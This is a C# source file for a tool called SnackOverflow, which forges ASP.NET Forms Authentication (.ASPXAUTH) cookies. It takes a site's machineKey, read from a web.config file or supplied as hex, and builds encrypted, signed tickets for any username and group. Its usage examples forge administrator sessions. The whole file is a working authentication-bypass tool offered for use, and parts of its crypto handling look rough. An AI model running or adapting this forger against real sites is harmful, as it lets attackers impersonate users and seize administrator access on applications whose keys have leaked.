using System.Security.Cryptography;
using System.Text;
using System.Xml;
using System.Text.Json;

namespace SnackOverflow
{
    public enum DecryptionType
    {
        Aes256,
        Aes128,
        Des,
        TripleDes
    }

    public enum ValidationType
    {
        HmacSha256,
        HmacSha1,
        HmacSha384,
        HmacSha512
    }

    public class SnackOverflowConfig
    {
        public string? ConfigPath { get; set; }
        public string? DecryptionKey { get; set; }
        public DecryptionType DecryptionType { get; set; } = DecryptionType.Aes256;
        public string? ValidationKey { get; set; }
        public ValidationType ValidationType { get; set; } = ValidationType.HmacSha256;
        public required string User { get; set; }
        public required string Group { get; set; }
    }

    public class SnackOverflow
    {
        private string _decryptionKey = null!;
        private string _validationKey = null!;
        private DecryptionType _decryptionType;
        private ValidationType _validationType;
        private string _user;
        private string _group;

        public static void Main(string[] args)
        {
            Console.WriteLine("SnackOverflow - Gatos LOVE cookies!");
            Console.WriteLine("ASP.NET Cookie generator for when you're hungry and authentication isn' strict!");
            Console.WriteLine("=======================================");

            try
            {
                var config = ParseCommandLineArgs(args);
                var snackOverflow = new SnackOverflow(config);

                // Create various types of cookies for the specified user
                snackOverflow.CreateFormsAuthCookie();
                snackOverflow.CreateSessionCookie();
                snackOverflow.CreateCustomEncryptedCookie();
                snackOverflow.CreateViewStateCookie();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error: {ex.Message}");
                PrintUsage();
                Environment.Exit(1);
            }
        }

        private static SnackOverflowConfig ParseCommandLineArgs(string[] args)
        {
            var config = new SnackOverflowConfig { User = "", Group = "" };

            for (int i = 0; i < args.Length; i++)
            {
                switch (args[i].ToLower())
                {
                    case "--config":
                    case "-c":
                        if (i + 1 >= args.Length) throw new ArgumentException("Config path required");
                        config.ConfigPath = args[++i];
                        break;
                    case "--decryptionkey":
                    case "-dk":
                        if (i + 1 >= args.Length) throw new ArgumentException("Decryption key required");
                        config.DecryptionKey = args[++i];
                        break;
                    case "--decryptiontype":
                    case "-dt":
                        if (i + 1 >= args.Length) throw new ArgumentException("Decryption type required");
                        if (!Enum.TryParse<DecryptionType>(args[++i], true, out var decType))
                            throw new ArgumentException($"Invalid decryption type: {args[i]}");
                        config.DecryptionType = decType;
                        break;
                    case "--validationkey":
                    case "-vk":
                        if (i + 1 >= args.Length) throw new ArgumentException("Validation key required");
                        config.ValidationKey = args[++i];
                        break;
                    case "--validationtype":
                    case "-vt":
                        if (i + 1 >= args.Length) throw new ArgumentException("Validation type required");
                        if (!Enum.TryParse<ValidationType>(args[++i], true, out var valType))
                            throw new ArgumentException($"Invalid validation type: {args[i]}");
                        config.ValidationType = valType;
                        break;
                    case "--user":
                    case "-u":
                        if (i + 1 >= args.Length) throw new ArgumentException("User required");
                        config.User = args[++i];
                        break;
                    case "--group":
                    case "-g":
                        if (i + 1 >= args.Length) throw new ArgumentException("Group required");
                        config.Group = args[++i];
                        break;
                    case "--help":
                    case "-h":
                        PrintUsage();
                        Environment.Exit(0);
                        break;
                    default:
                        throw new ArgumentException($"Unknown argument: {args[i]}");
                }
            }

            // Validate required parameters
            if (string.IsNullOrEmpty(config.ConfigPath))
            {
                if (string.IsNullOrEmpty(config.DecryptionKey))
                    throw new ArgumentException("When --config is not provided, -dk/--decryptionkey is required");
                if (string.IsNullOrEmpty(config.ValidationKey))
                    throw new ArgumentException("When --config is not provided, -vk/--validationkey is required");
            }

            if (string.IsNullOrEmpty(config.User))
                throw new ArgumentException("--user is required");

            if (string.IsNullOrEmpty(config.Group))
                throw new ArgumentException("--group is required");

            return config;
        }

        private static void PrintUsage()
        {
            Console.WriteLine("Usage: SnackOverflow [options]");
            Console.WriteLine("");
            Console.WriteLine("Options:");
            Console.WriteLine("  -c, --config <path>        Path to web.config file");
            Console.WriteLine("  -dk, --decryptionkey <key> Decryption key (hex string)");
            Console.WriteLine("  -dt, --decryptiontype <type> Decryption type (AES256, AES128, DES, TripleDES) [default: AES256]");
            Console.WriteLine("  -vk, --validationkey <key> Validation key (hex string)");
            Console.WriteLine("  -vt, --validationtype <type> Validation type (HMACSHA256, HMACSHA1, HMACSHA384, HMACSHA512) [default: HMACSHA256]");
            Console.WriteLine("  -u, --user <username>      Username for the cookie");
            Console.WriteLine("  -g, --group <groupname>    Group for the user");
            Console.WriteLine("  -h, --help                 Show this help message");
            Console.WriteLine("");
            Console.WriteLine("Examples:");
            Console.WriteLine("  SnackOverflow --config web.config --user admin --group administrators");
            Console.WriteLine("  SnackOverflow --decryptionkey A1B2C3D4E5F6789012345678901234567890ABCDEF1234567890ABCDEF123456 --validationkey F1E2D3C4B5A69870123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF01 --user administrator --group administrators");
        }


        private SnackOverflow(SnackOverflowConfig config)
        {
            ArgumentNullException.ThrowIfNull(config);
            
            if (!string.IsNullOrEmpty(config.ConfigPath))
            {
                LoadConfigFromFile(config.ConfigPath);
            }
            else
            {
                _decryptionKey = config.DecryptionKey ?? throw new ArgumentNullException(nameof(config.DecryptionKey));
                _validationKey = config.ValidationKey ?? throw new ArgumentNullException(nameof(config.ValidationKey));
                _decryptionType = config.DecryptionType;
                _validationType = config.ValidationType;
            }
            
            _user = config.User;
            _group = config.Group;
        }

        private void LoadConfigFromFile(string configPath)
        {
            var doc = new XmlDocument();
            doc.Load(configPath);

            var machineKeyNode = doc.SelectSingleNode("//system.web/machineKey");
            if (machineKeyNode == null)
                throw new InvalidOperationException("machineKey section not found in config file");

            _decryptionKey = machineKeyNode.Attributes?["decryptionKey"]?.Value ?? throw new InvalidOperationException("decryptionKey not found in config file");
            _validationKey = machineKeyNode.Attributes?["validationKey"]?.Value ?? throw new InvalidOperationException("validationKey not found in config file");

            // Parse decryption and validation types from config
            var decryptionTypeStr = machineKeyNode.Attributes?["decryption"]?.Value ?? "AES";
            var validationTypeStr = machineKeyNode.Attributes?["validation"]?.Value ?? "HMACSHA256";

            _decryptionType = ParseDecryptionType(decryptionTypeStr);
            _validationType = ParseValidationType(validationTypeStr);
        }

        private DecryptionType ParseDecryptionType(string type)
        {
            return type.ToUpper() switch
            {
                "AES" => DecryptionType.Aes256,
                "AES256" => DecryptionType.Aes256,
                "AES128" => DecryptionType.Aes128,
                "DES" => DecryptionType.Des,
                "3DES" => DecryptionType.TripleDes,
                _ => DecryptionType.Aes256
            };
        }

        private ValidationType ParseValidationType(string type)
        {
            return type.ToUpper() switch
            {
                "HMACSHA256" => ValidationType.HmacSha256,
                "HMACSHA1" => ValidationType.HmacSha1,
                "HMACSHA384" => ValidationType.HmacSha384,
                "HMACSHA512" => ValidationType.HmacSha512,
                _ => ValidationType.HmacSha256
            };
        }

        /// <summary>
        /// Creates a Forms Authentication cookie for the specified user
        /// Based on AspNetCore.LegacyAuthCookieCompat specification
        /// </summary>
        public void CreateFormsAuthCookie()
        {
            Console.WriteLine("\nCreating Forms Authentication Cookie...");
            Console.WriteLine($"Using Decryption Type: {_decryptionType}");
            Console.WriteLine($"Using Validation Type: {_validationType}");

            try
            {
                // Create proper ASP.NET Forms Authentication ticket
                string username = _user;
                string userData = _group;
                string cookiePath = "/";
                int version = 1;
                bool isPersistent = false;

                // Serialize ticket to binary format
                byte[] serializedTicket = SerializeTicket(username, version, isPersistent, userData, cookiePath);

                // Encrypt and sign - Technically this is a legacy method
                string cookieValue = EncryptAndSign(serializedTicket);

                Console.WriteLine($"Forms Auth Cookie Value: {cookieValue}");
                Console.WriteLine($"Cookie Name: .ASPXAUTH");
                Console.WriteLine($"User: {username}");
                Console.WriteLine($"Group: {_group}");
                Console.WriteLine($"Cookie Length: {cookieValue.Length} chars");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error creating Forms Auth cookie: {ex.Message}");
            }
        }

        public void CreateSessionCookie()
        {
            Console.WriteLine("\nCreating Session Cookie...");

            try
            {
                // Generate a session ID
                string sessionId = Guid.NewGuid().ToString("N");

                // Create session data
                var sessionData = new
                {
                    UserName = _user,
                    Role = _group,
                    LoginTime = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
                    SessionId = sessionId
                };

                string sessionJson = JsonSerializer.Serialize(sessionData);

                Console.WriteLine($"Session Cookie Value: {sessionJson}");
                Console.WriteLine($"Cookie Name: ASP.NET_SessionId");
                Console.WriteLine($"User: {_user}");
                Console.WriteLine($"Group: {_group}");
                Console.WriteLine($"Session ID: {sessionId}");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error creating session cookie: {ex.Message}");
            }
        }

        /// <summary>
        /// Creates a custom encrypted cookie using the machine key
        /// </summary>
        public void CreateCustomEncryptedCookie()
        {
            Console.WriteLine("\nCreating Custom Encrypted Cookie...");

            try
            {
                // Create custom data for the specified user
                var userData = new
                {
                    Username = _user,
                    Role = _group,
                    Permissions = new[] { "read", "write", "delete", "admin" },
                    LoginTime = DateTime.Now,
                    IsAdmin = _group.ToLower().Contains("admin")
                };

                string jsonData = JsonSerializer.Serialize(userData);

                // Encrypt using AES  - KISS method
                byte[] jsonBytes = Encoding.UTF8.GetBytes(jsonData);
                string encryptedData = EncryptAndSign(jsonBytes);

                Console.WriteLine($"Custom Encrypted Cookie Value: {encryptedData}");
                Console.WriteLine($"Cookie Name: .ASPXAUTH");
                Console.WriteLine($"User: {_user}");
                Console.WriteLine($"Group: {_group}");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error creating custom encrypted cookie: {ex.Message}");
            }
        }

        /// <summary>
        /// Creates a ViewState-like cookie
        /// </summary>
        public void CreateViewStateCookie()
        {
            Console.WriteLine("\nCreating ViewState Cookie...");

            try
            {
                // Create ViewState-like data
                var viewStateData = new
                {
                    User = _user,
                    Group = _group,
                    IsAuthenticated = true,
                    LastActivity = DateTime.Now,
                    PageState = "dashboard"
                };

                string jsonData = JsonSerializer.Serialize(viewStateData);
                
                string encodedData = Convert.ToBase64String(Encoding.UTF8.GetBytes(jsonData));

                Console.WriteLine($"ViewState Cookie Value: {encodedData}");
                Console.WriteLine($"Cookie Name: __VIEWSTATE");
                Console.WriteLine($"User: {_user}");
                Console.WriteLine($"Group: {_group}");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error creating ViewState cookie: {ex.Message}");
            }
        }

        /// <summary>
        /// Serialize FormsAuthenticationTicket to binary format
        /// Based on AspNetCore.LegacyAuthCookieCompat specification
        /// </summary>
        private byte[] SerializeTicket(string username, int version, bool isPersistent, string userData, string cookiePath)
        {
            using (var stream = new MemoryStream())
            {
                DateTime issueDate = DateTime.UtcNow;
                DateTime expirationDate = issueDate.AddHours(1);

                // Step 1: Serialization format version (0x01)
                stream.WriteByte(0x01);

                // Step 2: Ticket version (0x01)
                stream.WriteByte((byte)version);

                // Step 3: Issue date as UTC ticks (8 bytes, little-endian)
                long issueTicks = DateTimeToTicks(issueDate);
                stream.Write(BitConverter.GetBytes(issueTicks), 0, 8);

                // Step 4: Spacer byte (0xFE)
                stream.WriteByte(0xfe);

                // Step 5: Expiration date as UTC ticks (8 bytes, little-endian)
                long expirationTicks = DateTimeToTicks(expirationDate);
                stream.Write(BitConverter.GetBytes(expirationTicks), 0, 8);

                // Step 6: IsPersistent flag (0x00 or 0x01)
                stream.WriteByte((byte)(isPersistent ? 1 : 0));

                // Step 7: Username (7-bit length + UTF-16LE)
                WriteBinaryString(stream, username);

                // Step 8: User data (7-bit length + UTF-16LE)
                WriteBinaryString(stream, userData);

                // Step 9: Cookie path (7-bit length + UTF-16LE)
                WriteBinaryString(stream, cookiePath);

                // Step 10: Footer byte (0xFF)
                stream.WriteByte(0xff);

                return stream.ToArray();
            }
        }

        /// <summary>
        /// Convert datetime to .NET ticks (100-nanosecond intervals since 0001-01-01)...wow
        /// </summary>
        private long DateTimeToTicks(DateTime dt)
        {
            DateTime epoch = new DateTime(1, 1, 1);
            TimeSpan delta = dt - epoch;
            return (long)(delta.TotalSeconds * 10000000);
        }

        /// <summary>
        /// Write 7-bit variable-length encoded integer
        /// </summary>
        private void Write7BitEncodedInt(Stream stream, int value)
        {
            while (value >= 0x80)
            {
                stream.WriteByte((byte)(value | 0x80));
                value >>= 7;
            }
            stream.WriteByte((byte)value);
        }

        /// <summary>
        /// Write string as: 7-bit_encoded_length + UTF-16LE_characters
        /// </summary>
        private void WriteBinaryString(Stream stream, string value)
        {
            Write7BitEncodedInt(stream, value.Length);
            foreach (char c in value)
            {
                byte[] utf16Bytes = BitConverter.GetBytes(c);
                stream.Write(utf16Bytes, 0, 2); 
            }
        }

        /// <summary>
        /// Encrypt data using the configured decryption type
        /// </summary>
        private byte[] EncryptData(byte[] data, byte[] key, byte[] iv)
        {
            return _decryptionType switch
            {
                DecryptionType.Aes256 => EncryptAesCbc(data, key, iv, 256),
                DecryptionType.Aes128 => EncryptAesCbc(data, key, iv, 128),
                DecryptionType.Des => EncryptDesCbc(data, key, iv),
                DecryptionType.TripleDes => EncryptTripleDesCbc(data, key, iv),
                _ => EncryptAesCbc(data, key, iv, 256) // Default to AES-256
            };
        }

        /// <summary>
        /// Compute HMAC using the configured validation type
        /// </summary>
        private byte[] ComputeHmac(byte[] key, byte[] data)
        {
            return _validationType switch
            {
                ValidationType.HmacSha256 => ComputeHmacSha256(key, data),
                ValidationType.HmacSha1 => ComputeHmacSha1(key, data),
                ValidationType.HmacSha384 => ComputeHmacSha384(key, data),
                ValidationType.HmacSha512 => ComputeHmacSha512(key, data),
                _ => ComputeHmacSha256(key, data) // Default to HMAC-SHA256
            };
        }

        /// <summary>
        /// Get the appropriate IV size for the decryption type
        /// </summary>
        private int GetIvSize()
        {
            return _decryptionType switch
            {
                DecryptionType.Aes256 => 32,
                DecryptionType.Aes128 => 16,
                DecryptionType.Des => 8,
                DecryptionType.TripleDes => 8,
                _ => 32 // Default to AES-256 IV size
            };
        }

        /// <summary>
        /// Encrypt data using AES-CBC with specified key size
        /// </summary>
        private byte[] EncryptAesCbc(byte[] data, byte[] key, byte[] iv, int keySize)
        {
            using (var aes = Aes.Create())
            {
                aes.KeySize = keySize;
                // Ensure key is correct size - pad it, truncate it if needed
                byte[] adjustedKey = new byte[keySize / 8];
                Array.Copy(key, adjustedKey, Math.Min(key.Length, adjustedKey.Length));
                aes.Key = adjustedKey;
                aes.IV = iv;
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;

                using (var encryptor = aes.CreateEncryptor())
                using (var ms = new MemoryStream())
                {
                    using (var cs = new CryptoStream(ms, encryptor, CryptoStreamMode.Write))
                    {
                        cs.Write(data, 0, data.Length);
                    }
                    return ms.ToArray();
                }
            }
        }

        /// <summary>
        /// Encrypt data using DES-CBC
        /// </summary>
        private byte[] EncryptDesCbc(byte[] data, byte[] key, byte[] iv)
        {
            using (var des = DES.Create())
            {
                // Ensure key is correct size - pad it, truncate it whatever
                byte[] adjustedKey = new byte[8];
                Array.Copy(key, adjustedKey, Math.Min(key.Length, 8));
                des.Key = adjustedKey;
                
                // Ensure IV is correct size
                byte[] adjustedIv = new byte[8];
                Array.Copy(iv, adjustedIv, Math.Min(iv.Length, 8));
                des.IV = adjustedIv;
                des.Mode = CipherMode.CBC;
                des.Padding = PaddingMode.PKCS7;

                using (var encryptor = des.CreateEncryptor())
                using (var ms = new MemoryStream())
                {
                    using (var cs = new CryptoStream(ms, encryptor, CryptoStreamMode.Write))
                    {
                        cs.Write(data, 0, data.Length);
                    }
                    return ms.ToArray();
                }
            }
        }

        /// <summary>
        /// Encrypt data using TripleDES-CBC
        /// </summary>
        private byte[] EncryptTripleDesCbc(byte[] data, byte[] key, byte[] iv)
        {
            using (var tripleDes = TripleDES.Create())
            {
                // Ensure key is correct size - yeah we repeat ourselves
                byte[] adjustedKey = new byte[24];
                Array.Copy(key, adjustedKey, Math.Min(key.Length, 24));
                tripleDes.Key = adjustedKey;
                
                // Ensure IV is correct size
                byte[] adjustedIv = new byte[8];
                Array.Copy(iv, adjustedIv, Math.Min(iv.Length, 8));
                tripleDes.IV = adjustedIv;
                tripleDes.Mode = CipherMode.CBC;
                tripleDes.Padding = PaddingMode.PKCS7;

                using (var encryptor = tripleDes.CreateEncryptor())
                using (var ms = new MemoryStream())
                {
                    using (var cs = new CryptoStream(ms, encryptor, CryptoStreamMode.Write))
                    {
                        cs.Write(data, 0, data.Length);
                    }
                    return ms.ToArray();
                }
            }
        }

        /// <summary>
        /// Compute HMAC-SHA256 for the given data
        /// </summary>
        private byte[] ComputeHmacSha256(byte[] key, byte[] data)
        {
            using (var hmac = new HMACSHA256(key))
            {
                return hmac.ComputeHash(data);
            }
        }

        /// <summary>
        /// Compute HMAC-SHA1 for the given data
        /// </summary>
        private byte[] ComputeHmacSha1(byte[] key, byte[] data)
        {
            using (var hmac = new HMACSHA1(key))
            {
                return hmac.ComputeHash(data);
            }
        }

        /// <summary>
        /// Compute HMAC-SHA384 for the given data
        /// </summary>
        private byte[] ComputeHmacSha384(byte[] key, byte[] data)
        {
            using (var hmac = new HMACSHA384(key))
            {
                return hmac.ComputeHash(data);
            }
        }

        /// <summary>
        /// Compute HMAC-SHA512 for the given data
        /// </summary>
        private byte[] ComputeHmacSha512(byte[] key, byte[] data)
        {
            using (var hmac = new HMACSHA512(key))
            {
                return hmac.ComputeHash(data);
            }
        }

        /// <summary>
        /// Encrypt and sign using the configured decryption and validation types (Framework20SP2 mode)
        /// References: https://learn.microsoft.com/en-us/dotnet/api/system.web.configuration.machinekeysection.compatibilitymode?view=netframework-4.8.1
        /// </summary>
        private string EncryptAndSign(byte[] data)
        {
            // Convert hex strings to byte arrays
            byte[] decryptionKey = HexStringToByteArray(_decryptionKey);
            byte[] validationKey = HexStringToByteArray(_validationKey);

            // Create internal HMAC of the ticket data using configured validation type
            byte[] internalHash = ComputeHmac(validationKey, data);
            byte[] dataWithInternalHash = new byte[data.Length + internalHash.Length];
            Array.Copy(data, 0, dataWithInternalHash, 0, data.Length);
            Array.Copy(internalHash, 0, dataWithInternalHash, data.Length, internalHash.Length);

            // Prepend random IV-length bytes based on decryption type
            int ivSize = GetIvSize();
            byte[] randomIv = new byte[ivSize];
            Random.Shared.NextBytes(randomIv);
            byte[] plaintext = new byte[randomIv.Length + dataWithInternalHash.Length];
            Array.Copy(randomIv, 0, plaintext, 0, randomIv.Length);
            Array.Copy(dataWithInternalHash, 0, plaintext, randomIv.Length, dataWithInternalHash.Length);

            // Encrypt using configured decryption type with ZERO IV (Framework20SP2 compatibility)
            byte[] zeroIv = new byte[16]; // Block size is always 16 for compatibility
            byte[] encrypted = EncryptData(plaintext, decryptionKey, zeroIv);

            // Create external HMAC of the encrypted data using configured validation type
            byte[] externalSignature = ComputeHmac(validationKey, encrypted);

            // Combine and hex-encode (Remember: ASP.NET uses HEX not BASE64)
            byte[] finalData = new byte[encrypted.Length + externalSignature.Length];
            Array.Copy(encrypted, 0, finalData, 0, encrypted.Length);
            Array.Copy(externalSignature, 0, finalData, encrypted.Length, externalSignature.Length);

            return Convert.ToHexString(finalData);
        }



        /// <summary>
        /// Convert hex string to byte array
        /// </summary>
        private byte[] HexStringToByteArray(string hex)
        {
            if (string.IsNullOrEmpty(hex))
                return new byte[0];
                
            // Ensure even length by padding with '0' if necessary
            if (hex.Length % 2 != 0)
                hex = "0" + hex;
                
            int length = hex.Length;
            byte[] bytes = new byte[length / 2];
            for (int i = 0; i < length; i += 2)
            {
                bytes[i / 2] = Convert.ToByte(hex.Substring(i, 2), 16);
            }
            return bytes;
        }
    }
}